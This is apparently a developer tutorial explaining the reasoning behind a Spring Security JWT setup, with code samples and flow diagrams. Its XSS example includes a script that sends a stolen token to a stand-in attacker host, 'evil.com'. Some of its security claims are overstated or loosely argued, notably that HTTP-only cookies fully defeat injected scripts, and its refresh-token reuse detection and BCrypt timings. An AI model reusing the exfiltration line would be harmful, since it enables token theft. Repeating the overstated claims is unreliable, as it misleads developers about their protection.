# The Ultimate Spring Security Guide - Understanding the WHY

## 🎯 Philosophy: Understanding WHY, Not Just WHAT

This guide explains **WHY** we implement Spring Security features the way we do, not just **WHAT** the code does. After reading this, you'll understand the security architecture better than most tutorials teach.

---

## Table of Contents
1. [Why JWT Over Sessions](#why-jwt-over-sessions)
2. [Why Store Refresh Tokens in Database](#why-store-refresh-tokens-in-database)
3. [Why HTTP-Only Cookies](#why-http-only-cookies)
4. [Why Refresh Token Rotation](#why-refresh-token-rotation)
5. [Why BCrypt for Passwords](#why-bcrypt-for-passwords)
6. [Why Roles in JWT Claims](#why-roles-in-jwt-claims)
7. [Why Short-Lived Access Tokens](#why-short-lived-access-tokens)
8. [Why CORS with Credentials](#why-cors-with-credentials)
9. [Architecture Diagrams](#architecture-diagrams)
10. [Security Trade-offs](#security-trade-offs)

---

## Why JWT Over Sessions?

### ❌ The Traditional Session Approach:
```
Client                    Server
  │                         │
  │──────Login─────────────>│
  │                         │ Create session in memory
  │<──────Cookie────────────│ sessionId=abc123
  │                         │
  │──────Request───────────>│
  │ Cookie: sessionId       │ Lookup session in memory
  │<──────Response──────────│
```

**Problems:**
- **Server State:** Server must store all sessions in memory/Redis
- **Scaling:** All servers need access to shared session storage
- **Sticky Sessions:** Load balancers must route user to same server
- **Memory Cost:** Each user = memory overhead

### ✅ The JWT Approach:
```
Client                    Server
  │                         │
  │──────Login─────────────>│
  │                         │ Generate JWT (stateless)
  │<──────JWT───────────────│ eyJhbGc...
  │                         │
  │──────Request───────────>│
  │ Authorization: Bearer   │ Verify JWT signature
  │<──────Response──────────│ No database/memory lookup!
```

**Benefits:**
- **Stateless:** No server-side session storage needed
- **Scalable:** Any server can validate JWT independently
- **Performance:** No database lookup on every request
- **Microservices:** Easy to share auth across services

**Why This Matters:**
- You can scale horizontally (add more servers) without sharing session state
- Each server is independent - no single point of failure
- Lower infrastructure costs (no Redis/Memcached for sessions)

---

## Why Store Refresh Tokens in Database?

### 🤔 "Wait, if JWTs are stateless, why store refresh tokens?"

**The Problem with Purely Stateless JWTs:**
```java
// Access token expires in 15 minutes
// If token is stolen, attacker has 15 minutes to use it
// NO WAY to revoke it before expiration!

// Logout doesn't work:
// JWT is valid until expiration - logout is just UI pretend
```

### ✅ The Hybrid Approach (Best of Both Worlds):

```
Access Token (JWT)           Refresh Token (DB-stored)
├─ Short-lived (15 min)      ├─ Long-lived (7 days)
├─ Stateless                 ├─ Server-side validation
├─ Can't be revoked          ├─ CAN be revoked (logout!)
├─ High performance          ├─ Used infrequently
└─ Low security risk         └─ High security risk (stored securely)
```

**Why This Works:**
1. **Access tokens** are short-lived - even if stolen, limited damage
2. **Refresh tokens** can be revoked - logout actually works!
3. **Performance** - Most requests use stateless access token
4. **Security** - Can revoke all sessions by deleting refresh tokens

### Real-World Example:
```java
// User logs in on phone and laptop
// Both get their own refresh tokens in database
refreshTokens:
  - token: "abc123", user_id: 1, device: "iPhone"
  - token: "xyz789", user_id: 1, device: "MacBook"

// User clicks "Log out all devices"
// Simply delete all refresh tokens from database!
DELETE FROM refresh_tokens WHERE user_id = 1;

// Now:
// - Old access tokens expire in 15 min max
// - Can't get new access tokens (refresh tokens deleted)
// - User is forced to re-login on all devices
```

**Why We Store in Database:**
- ✅ **Immediate Revocation** - Logout works instantly (delete from DB)
- ✅ **Expiry Enforcement** - DB expiry can't be tampered with
- ✅ **Audit Trail** - See when/where tokens are used
- ✅ **Multi-Device Control** - Revoke specific devices
- ✅ **Security Breach Response** - Revoke all tokens if compromised

---

## Why HTTP-Only Cookies?

### ❌ localStorage/sessionStorage (What Most Tutorials Show):
```javascript
// Login
const response = await fetch('/auth/login', { /*...*/ });
const { accessToken } = await response.json();

// Store in localStorage - BAD!
localStorage.setItem('token', accessToken);

// Send manually on every request
fetch('/api/data', {
    headers: {
        'Authorization': `Bearer ${localStorage.getItem('token')}`
    }
});
```

**Security Vulnerability - XSS Attack:**
```javascript
// Attacker injects malicious script on your site
<script>
  // Steal token from localStorage
  const token = localStorage.getItem('token');
  
  // Send to attacker's server
  fetch('https://evil.com/steal', {
      method: 'POST',
      body: JSON.stringify({ token })
  });
</script>

// Now attacker has your token! Game over.
```

### ✅ HTTP-Only Cookies (Secure Approach):
```javascript
// Login - server sets HTTP-only cookie
fetch('/auth/login', { credentials: 'include' });
// Response headers: Set-Cookie: accessToken=eyJ...; HttpOnly; Secure

// Make authenticated request
fetch('/api/data', { credentials: 'include' });
// Browser automatically sends cookie - you don't touch it!
```

**Why This Is Secure:**
```javascript
// Attacker tries to steal token
document.cookie; // "sessionId=abc123" ← only non-HTTPOnly cookies
// HTTP-only cookie is INVISIBLE to JavaScript!

// Attacker cannot:
// - Read the cookie
// - Copy the cookie
// - Send it anywhere
```

**Cookie Security Features:**
```java
Cookie accessToken = new Cookie("accessToken", token);
accessToken.setHttpOnly(true);  // ← JavaScript can't access
accessToken.setSecure(true);    // ← Only sent over HTTPS
accessToken.setPath("/");       // ← Sent to all paths
accessToken.setMaxAge(900);     // ← Expires in 15 min
accessToken.setAttribute("SameSite", "Strict");  // ← CSRF protection
```

**Why This Matters:**
- **XSS Protection:** Even if attacker injects JavaScript, they can't steal tokens
- **Automatic:** Browser handles cookie management - no manual code
- **Convenient:** No localStorage management, no Authorization header logic

---

## Why Refresh Token Rotation?

### ❌ Naive Approach (Reuse Same Refresh Token):
```java
// User logs in, gets refresh token: "abc123"
// Token "abc123" is valid for 7 days

// Day 1: User refreshes, still uses "abc123"
// Day 2: User refreshes, still uses "abc123"
// Day 3: Token "abc123" gets stolen! 😱
// Day 4: Attacker uses "abc123" - WORKS! 😱
// Day 5: Real user uses "abc123" - WORKS! 😱
// ⚠️ Both attacker and real user can use same token!
```

### ✅ Refresh Token Rotation (Security Best Practice):
```java
// User logs in, gets refresh token: "abc123"
refreshTokens:
  - token: "abc123", user_id: 1

// User refreshes access token
POST /auth/refresh
Cookie: refreshToken=abc123

// Server does:
1. Validate "abc123" exists in DB ✓
2. Generate NEW refresh token: "xyz789"
3. DELETE old token "abc123" from DB
4. Save new token "xyz789" to DB
5. Set new cookie: refreshToken=xyz789

refreshTokens:
  - token: "xyz789", user_id: 1  ← New token only!
```

**Security Benefit - Stolen Token Detection:**
```java
// Scenario: Token "abc123" gets stolen
// Attacker uses it first:

// Attacker: POST /auth/refresh (cookie: abc123)
// Server: ✓ Valid, delete abc123, create xyz789
// Attacker now has: xyz789
// Database now has: xyz789 only

// Real user tries to use stolen token:
// User: POST /auth/refresh (cookie: abc123)
// Server: ❌ Token "abc123" not in database!
// Server: ⚠️ SECURITY ALERT - Token reuse detected!
// Server: Revoke ALL tokens for this user
// Both attacker and user are logged out

// Now user must re-login with password
// Attacker can't get back in without password!
```

**Why Rotation Works:**
```
Normal Flow:
  Token A → Token B → Token C → Token D
  Each token used once, then deleted

Stolen Token Flow:
  Real User: Token A
  Stolen at this point → Attacker has copy of Token A
  
  Attacker uses Token A first:
    Server: Delete Token A, create Token B
    Attacker has Token B
  
  Real User tries to use Token A:
    Server: Token A not found! ← Reuse detected!
    Server: Revoke all tokens for this user
    
  Result: Both logged out, password required
```

**Implementation in Code:**
```java
@PostMapping("/refresh")
public ResponseEntity<?> refresh(...) {
    RefreshToken oldToken = refreshTokenRepo.findByToken(token);
    
    // Generate NEW refresh token
    String newTokenString = jwtService.createRefreshTokenString();
    
    // DELETE old token (critical for security!)
    refreshTokenRepo.delete(oldToken);
    
    // Save NEW token
    RefreshToken newToken = RefreshToken.builder()
        .token(newTokenString)
        .user(oldToken.getUser())
        .expiryDate(Instant.now().plusSeconds(7 * 24 * 3600))
        .build();
    refreshTokenRepo.save(newToken);
    
    // Return new tokens
    return ResponseEntity.ok(new TokenResponse(
        newAccessToken,
        newTokenString  // ← NEW refresh token!
    ));
}
```

**Why We Delete Old Tokens:**
- ✅ Prevents token reuse (detects stolen tokens)
- ✅ Limits number of valid tokens per user
- ✅ Forces re-authentication if token theft detected
- ✅ Industry best practice (OAuth 2.0 recommends this)

---

## Why BCrypt for Passwords?

### ❌ What NOT to Do:
```java
// Plain text - NEVER DO THIS! 😱
user.setPassword(request.getPassword());
// Database: "password123" ← Anyone with DB access sees it

// MD5/SHA256 - Better, but still bad
user.setPassword(md5(request.getPassword()));
// Database: "482c811da5d5b4bc6d497ffa98491e38"
// Rainbow table: Look up hash → "password123"
// Attacker can crack millions of hashes per second
```

### ✅ BCrypt (Adaptive Hashing):
```java
// BCrypt with work factor (cost)
String hash = passwordEncoder.encode("password123");
// Database: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy"

// Components of BCrypt hash:
// $2a$ ← Algorithm identifier
// 10   ← Work factor (2^10 = 1,024 iterations)
// N9qo8uLOickgx2ZMRZoMye ← Salt (random, unique per password)
// IjZAgcfl7p92ldGxad68LJZdL17lhWy ← Actual hash
```

**Why BCrypt Is Superior:**

1. **Built-in Salt (No Rainbow Tables):**
```java
// Same password, different users, different hashes!
User 1: "password123" → "$2a$10$N9qo...lhWy"
User 2: "password123" → "$2a$10$X7rt...kLpZ"
// Rainbow tables useless - each hash is unique
```

2. **Adaptive Cost Factor (Future-Proof):**
```java
// 2020: Work factor = 10 (1,024 iterations)
// CPUs get faster...

// 2030: Work factor = 12 (4,096 iterations)
// Same security level despite faster hardware

// Configure in SecurityBeansConfig:
@Bean
public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);  // Adjust as needed
}
```

3. **Intentionally Slow (Brute-Force Protection):**
```
MD5:     1,000,000,000 hashes/second
SHA256:    10,000,000 hashes/second
BCrypt:        50,000 hashes/second ← Intentionally slow!

// To crack "password123":
MD5:     0.001 seconds
BCrypt:  20 seconds per attempt
         
// To crack "MySecureP@ssw0rd!":
MD5:     Few hours
BCrypt:  Millions of years
```

**Real-World Impact:**
```java
// Attacker gets database dump
users:
  - username: "john", password: "$2a$10$N9qo...lhWy"
  - username: "jane", password: "$2a$10$X7rt...kLpZ"

// Attacker tries to crack passwords:
// At 50,000 attempts/second:
//   Weak password: Days/weeks
//   Strong password: Years/decades
//   
// Compare to MD5 (1 billion/sec):
//   Weak password: Seconds
//   Strong password: Hours/days
```

**Why This Matters:**
- ✅ Protects users even if database is stolen
- ✅ Gives you time to notify users and force password resets
- ✅ Makes brute-force attacks economically infeasible
- ✅ Industry standard (OWASP recommendation)

---

## Why Roles in JWT Claims?

### 🤔 "Should I store roles in JWT or always fetch from database?"

### Option 1: Fetch Roles Every Request (Database Hit):
```java
@GetMapping("/api/admin")
public String adminOnly(Authentication auth) {
    // Fetch user from database
    User user = userRepository.findByUsername(auth.getName());
    
    // Check roles
    if (user.getRoles().contains(Role.ROLE_ADMIN)) {
        return "Admin data";
    }
    throw new AccessDeniedException("Not admin");
}

// Every API request = 1 database query
// 1000 requests/sec = 1000 database queries/sec 😰
```

### Option 2: Roles in JWT (Stateless, Fast):
```java
// Generate JWT with roles
String jwt = jwtService.generateAccessToken(
    username,
    List.of("ROLE_ADMIN", "ROLE_CUSTOMER")  // ← Roles embedded
);

// JWT payload:
{
  "sub": "john",
  "roles": ["ROLE_ADMIN", "ROLE_CUSTOMER"],
  "iat": 1707850000,
  "exp": 1707850900
}

// On every request, JwtAuthenticationFilter does:
Claims claims = jwtService.parseClaims(token);
List<String> roles = claims.get("roles", List.class);

// Create authorities from JWT (NO database hit)
List<GrantedAuthority> authorities = roles.stream()
    .map(SimpleGrantedAuthority::new)
    .toList();

// Set SecurityContext
SecurityContextHolder.getContext().setAuthentication(
    new UsernamePasswordAuthenticationToken(username, null, authorities)
);

// Controller automatically has roles from JWT!
@GetMapping("/api/admin")
@PreAuthorize("hasRole('ADMIN')")  // ← Works without DB query!
public String adminOnly() {
    return "Admin data";
}
```

**Performance Comparison:**
```
Database Approach:
  1000 requests/sec × 10ms query = 10 seconds of DB time
  Database becomes bottleneck
  
JWT Approach:
  1000 requests/sec × 0.1ms JWT decode = 0.1 seconds
  100× faster!
```

**Why This Works:**
- ✅ **Performance:** No database hit on every request
- ✅ **Scalability:** Stateless validation scales infinitely
- ✅ **Simplicity:** Spring Security `@PreAuthorize` just works

**But What If Roles Change?**
```java
// Scenario: Admin revokes user's ADMIN role
// Problem: User's access token still has ROLE_ADMIN in JWT!

// Solution: Short-lived access tokens (15 min)
// User's admin access expires in max 15 minutes
// When they refresh, new JWT has updated roles

// For immediate revocation:
// Delete user's refresh token from database
// Next refresh attempt fails → forced to re-login
// New login → new JWT with new roles
```

**Trade-off:**
- ❌ Role changes take up to 15 min to propagate
- ✅ Acceptable for most applications
- ✅ Can reduce to 5 min if needed
- ✅ Critical changes: Delete refresh token (immediate logout)

---

## Why Short-Lived Access Tokens?

### 🎯 The Security vs Convenience Balance

**Scenario: Token Gets Stolen**
```
Access Token Lifetime = 15 minutes
Refresh Token Lifetime = 7 days

If access token stolen:
  ✓ Attacker has 15 minutes max
  ✓ Token auto-expires
  ✓ Attacker can't get new token (needs refresh token)

If refresh token stolen:
  ✗ Attacker can get new access tokens for 7 days
  ✗ But: Refresh token in HTTP-only cookie (hard to steal)
  ✗ But: Refresh token rotates on each use (theft detected)
  ✗ But: Stored in DB (can be revoked)
```

**Why 15 Minutes?**
```java
// Too short (5 min):
// - User refreshes every 5 min
// - Lots of refresh API calls
// - Poor mobile experience (battery drain)

// Too long (1 hour):
// - Stolen token valid for 1 hour
// - Role changes take 1 hour to propagate
// - Higher security risk

// Sweet spot (15 min):
// - Refresh every 15 min (acceptable)
// - Limited damage if stolen
// - Balance of security & UX
```

**Configuration:**
```yaml
# application.yml
security:
  jwt:
    access-token-expiry-minutes: 15   # Adjust based on your needs
    refresh-token-expiry-days: 7
```

**When to Adjust:**
```
High Security Applications (Banking):
  access-token: 5 minutes
  refresh-token: 1 day

Normal Applications (E-commerce):
  access-token: 15 minutes
  refresh-token: 7 days

Low Security Applications (Public data):
  access-token: 1 hour
  refresh-token: 30 days
```

---

## Why CORS with Credentials?

### 🤔 "Why can't my frontend read the cookie?"

**The Problem:**
```javascript
// Frontend (http://localhost:3000)
fetch('http://localhost:8080/api/data', {
    credentials: 'include'  // ← Try to send cookies
});

// Browser blocks with error:
// ❌ "Access to fetch has been blocked by CORS policy:
//     The value of the 'Access-Control-Allow-Credentials' header
//     in the response is '' which must be 'true' when the request's
//     credentials mode is 'include'."
```

**Why This Happens:**
```
Same-Origin Policy:
  ❌ http://localhost:3000 → http://localhost:8080 (different ports)
  ❌ http://myapp.com → http://api.myapp.com (different subdomains)
  ✓ http://myapp.com → http://myapp.com (same origin)

When origin differs:
  1. Browser sends OPTIONS preflight request
  2. Server must explicitly allow the origin
  3. Server must explicitly allow credentials
  4. Only then browser sends actual request with cookies
```

**The Solution:**
```java
@Bean
public CorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration config = new CorsConfiguration();
    
    // CRITICAL: Specify exact origins (not "*")
    config.setAllowedOrigins(List.of(
        "http://localhost:3000",
        "https://myapp.com"
    ));
    // ❌ config.setAllowedOrigins(List.of("*")); // Won't work with credentials!
    
    // Allow cookies
    config.setAllowCredentials(true);  // ← REQUIRED for cookies
    
    // Allow common methods
    config.setAllowedMethods(List.of("GET", "POST", "PUT", "DELETE", "OPTIONS"));
    
    // Allow all headers (or specify specific ones)
    config.setAllowedHeaders(List.of("*"));
    
    // Cache preflight response for 1 hour
    config.setMaxAge(3600L);
    
    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/**", config);
    return source;
}
```

**Why You Can't Use Wildcard with Credentials:**
```java
// ❌ DOESN'T WORK:
config.setAllowedOrigins(List.of("*"));
config.setAllowCredentials(true);

// Browser error:
// "Credential is not supported if the CORS header
//  'Access-Control-Allow-Origin' is '*'"

// WHY: Security risk!
// Allowing credentials from ANY origin = any website can steal cookies
```

**Real Flow:**
```
1. Browser sends OPTIONS (preflight):
   Origin: http://localhost:3000
   
2. Server responds:
   Access-Control-Allow-Origin: http://localhost:3000
   Access-Control-Allow-Credentials: true
   Access-Control-Allow-Methods: GET, POST, ...
   
3. Browser sends actual request:
   Origin: http://localhost:3000
   Cookie: accessToken=eyJ...
   
4. Server accepts and processes request
```

**Why This Matters:**
- ✅ Enables modern SPA (Single Page App) architecture
- ✅ Securely allows cross-origin requests with credentials
- ✅ Prevents malicious sites from making authenticated requests

---

## Architecture Diagrams

### Complete Authentication Flow

```
┌─────────────────────────────────────────────────────────────────────┐
│                         REGISTRATION                                 │
└─────────────────────────────────────────────────────────────────────┘

Client                    AuthController              Database
  │                             │                         │
  │ POST /auth/register         │                         │
  │ { username, email,          │                         │
  │   password, role }          │                         │
  ├────────────────────────────>│                         │
  │                             │ Check duplicates        │
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ Hash password (BCrypt)  │
  │                             │ Assign role             │
  │                             │ Save user               │
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │ 201 Created                 │                         │
  │ { userId, username,         │                         │
  │   email, roles }            │                         │
  │<────────────────────────────┤                         │

┌─────────────────────────────────────────────────────────────────────┐
│                            LOGIN                                     │
└─────────────────────────────────────────────────────────────────────┘

Client                    AuthController              Database
  │                             │                         │
  │ POST /auth/login            │                         │
  │ { username, password }      │                         │
  ├────────────────────────────>│                         │
  │                             │ AuthenticationManager   │
  │                             │ verifies credentials    │
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ Generate JWT access token (15 min)
  │                             │ Generate refresh token string
  │                             │ Delete old refresh tokens (optional)
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ Save refresh token to DB
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │ 200 OK                      │                         │
  │ Set-Cookie: accessToken     │                         │
  │ Set-Cookie: refreshToken    │                         │
  │ Body: { accessToken,        │                         │
  │         refreshToken,       │                         │
  │         roles }             │                         │
  │<────────────────────────────┤                         │

┌─────────────────────────────────────────────────────────────────────┐
│                      AUTHENTICATED REQUEST                           │
└─────────────────────────────────────────────────────────────────────┘

Client              JwtAuthenticationFilter         Controller
  │                        │                            │
  │ GET /api/private       │                            │
  │ Cookie: accessToken    │                            │
  ├───────────────────────>│                            │
  │                        │ Extract JWT from cookie    │
  │                        │ Verify signature           │
  │                        │ Check expiration           │
  │                        │ Load user from JWT claims  │
  │                        │ Set SecurityContext        │
  │                        ├───────────────────────────>│
  │                        │                            │ @PreAuthorize checks
  │                        │                            │ Execute business logic
  │                        │<───────────────────────────┤
  │ 200 OK                 │                            │
  │ { data }               │                            │
  │<───────────────────────┤                            │

┌─────────────────────────────────────────────────────────────────────┐
│                       TOKEN REFRESH                                  │
└─────────────────────────────────────────────────────────────────────┘

Client                    AuthController              Database
  │                             │                         │
  │ POST /auth/refresh          │                         │
  │ Cookie: refreshToken        │                         │
  ├────────────────────────────>│                         │
  │                             │ Extract refresh token   │
  │                             │ Lookup in database      │
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ Validate expiry         │
  │                             │ Generate NEW access token
  │                             │ Generate NEW refresh token
  │                             │ DELETE old refresh token
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ SAVE new refresh token  │
  │                             ├────────────────────────>│
  │                             │<───────────────────────���┤
  │ 200 OK                      │                         │
  │ Set-Cookie: accessToken     │                         │
  │ Set-Cookie: refreshToken    │                         │
  │ Body: { accessToken,        │                         │
  │         refreshToken (NEW!),│                         │
  │         roles }             │                         │
  │<────────────────────────────┤                         │

┌─────────────────────────────────────────────────────────────────────┐
│                          LOGOUT                                      │
└──────────────────────────────────────────────��──────────────────────┘

Client                    AuthController              Database
  │                             │                         │
  │ POST /auth/logout           │                         │
  │ Cookie: refreshToken        │                         │
  ├────────────────────────────>│                         │
  │                             │ Extract refresh token   │
  │                             │ Delete from database    │
  │                             ├────────────────────────>│
  │                             │<────────────────────────┤
  │                             │ Clear cookies           │
  │ 200 OK                      │                         │
  │ Set-Cookie: accessToken=;   │                         │
  │             Max-Age=0       │                         │
  │ Set-Cookie: refreshToken=;  │                         │
  │             Max-Age=0       │                         │
  │<────────────────────────────┤                         │
```

---

## Security Trade-offs

### Design Decision Matrix

| Decision | Security ↑ | Convenience ↓ | Why This Balance? |
|----------|-----------|--------------|-------------------|
| **Access token: 15 min** | ⭐⭐⭐ | ⭐⭐⭐ | Stolen token valid for 15 min max. Acceptable UX (refresh in background). |
| **Refresh token: 7 days** | ⭐⭐⭐ | ⭐⭐⭐⭐ | Stay logged in for a week. Revocable via DB. |
| **HTTP-only cookies** | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐ | XSS protection. Automatic management. Slight CORS setup. |
| **Refresh token rotation** | ⭐⭐⭐⭐⭐ | ⭐⭐⭐ | Detects theft. Prevents reuse. Client gets new token automatically. |
| **BCrypt work factor: 10** | ⭐⭐⭐⭐ | ⭐⭐⭐⭐ | Protects passwords. ~50-100ms hash time (acceptable for login). |
| **Roles in JWT** | ⭐⭐⭐ | ⭐⭐⭐⭐⭐ | Fast (no DB hit). Role changes take 15 min. Acceptable trade-off. |
| **DB-stored refresh tokens** | ⭐⭐⭐⭐⭐ | ⭐⭐⭐⭐ | Immediate revocation. Slight DB overhead. Worth it. |

### When to Adjust

**Higher Security (Banking, Healthcare):**
```yaml
security:
  jwt:
    access-token-expiry-minutes: 5   # More frequent refresh
    refresh-token-expiry-days: 1      # Force re-login daily
```
```java
// Stricter cookie settings
cookie.setSecure(true);  // HTTPS only
cookie.setAttribute("SameSite", "Strict");  // CSRF protection
```

**Lower Security (Public Data Apps):**
```yaml
security:
  jwt:
    access-token-expiry-minutes: 60  # Less frequent refresh
    refresh-token-expiry-days: 30    # Stay logged in longer
```

---

## Summary: The Complete Picture

### What We Built:
1. **Stateless JWTs** for scalability
2. **Hybrid approach** (short access + long refresh) for security
3. **HTTP-only cookies** for XSS protection
4. **Refresh token rotation** for theft detection
5. **BCrypt hashing** for password security
6. **CORS with credentials** for modern SPAs

### Why It Works:
- ✅ **Performance:** Stateless access tokens = no DB hits
- ✅ **Security:** Multiple layers of protection
- ✅ **Scalability:** Horizontal scaling without session sharing
- ✅ **Convenience:** Cookies handle token management automatically
- ✅ **Revocation:** Refresh tokens in DB enable logout
- ✅ **Modern:** Works with React, Vue, Angular, mobile apps

### The Security Model:
```
Access Token:
├─ Short-lived (15 min)
├─ Stateless (fast)
├─ Limited damage if stolen
└─ Can't be revoked (acceptable trade-off)

Refresh Token:
├─ Long-lived (7 days)
├─ DB-validated (revocable)
├─ HTTP-only cookie (XSS protection)
├─ Rotates on use (theft detection)
└─ High security priority

Database:
├─ Passwords (BCrypt hashed)
├─ Refresh tokens (revocable)
└─ User roles (embedded in JWT for speed)
```

---

## Further Reading

- [OAuth 2.0 Best Practices](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [JWT Best Practices](https://datatracker.ietf.org/doc/html/rfc8725)
- [Spring Security Documentation](https://docs.spring.io/spring-security/reference/index.html)

---

**This codebase implements industry best practices. You now understand WHY, not just WHAT. 🎉**
